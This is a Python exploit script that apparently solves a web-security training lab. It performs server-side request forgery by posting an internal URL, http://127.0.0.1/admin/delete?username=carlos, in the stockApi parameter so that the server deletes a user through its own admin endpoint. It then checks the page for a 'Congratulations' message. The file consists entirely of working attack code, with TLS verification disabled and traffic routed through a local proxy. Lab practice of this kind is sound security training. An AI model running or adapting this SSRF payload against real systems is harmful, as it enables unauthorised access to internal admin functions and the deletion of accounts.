import requests
import sys
import urllib3
import time

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
proxies = {'http': 'http://127.0.0.1:8080', 'https': 'http://127.0.0.1:8080'}

def ssrf(s, url):
    ssrf = "http://127.0.0.1/admin/delete?username=carlos"
    print("[*] Performing SSRF to delete user carlos")
    data = {"stockApi": f"{ssrf}"}
    r = s.post(url + "/product/stock", verify=False, proxies=proxies, data=data, timeout=10)
    if r.status_code == 200 or r.status_code == 302:
        return True
    return False

def check_solved(s, url, retries=5, delay=1.5):
    for attempt in range(retries):
        r = s.get(url + "/", verify=False, proxies=proxies, timeout=10)
        if "Congratulations" in r.text:
            print("[+] Lab solved!")
            return True
        if attempt < retries - 1:
            time.sleep(delay)
    print("[-] Lab not solved yet")
    return False

def main():
    if len(sys.argv) != 2:
        print(f"[+] Usage: {sys.argv[0]} <URL>")
        sys.exit(0)

    url = sys.argv[1].strip().rstrip("/")
    s = requests.Session()

    ssrf(s, url)
    check_solved(s, url)

if __name__=="__main__":
    main()